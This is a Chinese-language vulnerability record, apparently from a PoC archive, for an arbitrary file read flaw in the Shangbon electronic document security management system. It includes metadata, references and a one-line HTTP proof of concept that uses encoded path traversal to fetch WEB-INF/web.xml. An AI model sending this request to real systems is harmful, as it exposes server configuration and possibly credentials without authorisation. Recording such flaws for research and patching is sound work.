---
title: 上邦电子文档安全管理系统 skins 任意文件读取漏洞
cve: ''
severity: 高危
type: 任意文件或目录访问
vendor: ''
product: 上邦电子文档安全管理系统
published: '2025-10-23'
poc: Public
language: http
source: https://vip.vulbox.com/detail/1981271143599968256
biupoc_url: https://poc.biu.life/ti/B5lp9YySlpEX2uQ1wf3LktCsyq48GaYecwkQkCEJaomNMjZO4vzl0EgT3Wx1LAE0HZhnIHqADK6OEFKgRggbTKHVUPN3XRXBL3IFTDp-uDuZCzyflVZWp5fZ4mij9A
references:
- https://www.oscs1024.com/hd/MPS-61un-tzxm
- https://www.shangbon.com/news/4360.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%94%B5%E5%AD%90%E6%96%87%E6%A1%A3%E5%AE%89%E5%85%A8%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F/%E7%94%B5%E5%AD%90%E6%96%87%E6%A1%A3%E5%AE%89%E5%85%A8%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9FV6.0%E6%8E%A5%E5%8F%A3backup%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD%E6%BC%8F%E6%B4%9E.md
- https://www.gm7.org/archives/32778
---

# 上邦电子文档安全管理系统 skins 任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/B5lp9YySlpEX2uQ1wf3LktCsyq48GaYecwkQkCEJaomNMjZO4vzl0EgT3Wx1LAE0HZhnIHqADK6OEFKgRggbTKHVUPN3XRXBL3IFTDp-uDuZCzyflVZWp5fZ4mij9A) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：任意文件或目录访问
- **影响产品**：上邦电子文档安全管理系统
- **收录日期**：2025-10-23
- **PoC 状态**：Public

## 描述

上邦电子文档安全管理系统 skins 任意文件读取漏洞

## PoC

```http
GET /docsafe/sc/skins/..%5C..%5C..%5CWEB-INF%5Cweb.xml HTTP/1.1
```

独立文件：[`pocs/2025/2025_上邦电子文档安全管理系统-skins-任意文件读取漏洞.http`](../../pocs/2025/2025_上邦电子文档安全管理系统-skins-任意文件读取漏洞.http)


## 参考链接

- 来源：https://vip.vulbox.com/detail/1981271143599968256
- https://www.oscs1024.com/hd/MPS-61un-tzxm
- https://www.shangbon.com/news/4360.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%94%B5%E5%AD%90%E6%96%87%E6%A1%A3%E5%AE%89%E5%85%A8%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F/%E7%94%B5%E5%AD%90%E6%96%87%E6%A1%A3%E5%AE%89%E5%85%A8%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9FV6.0%E6%8E%A5%E5%8F%A3backup%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD%E6%BC%8F%E6%B4%9E.md
- https://www.gm7.org/archives/32778
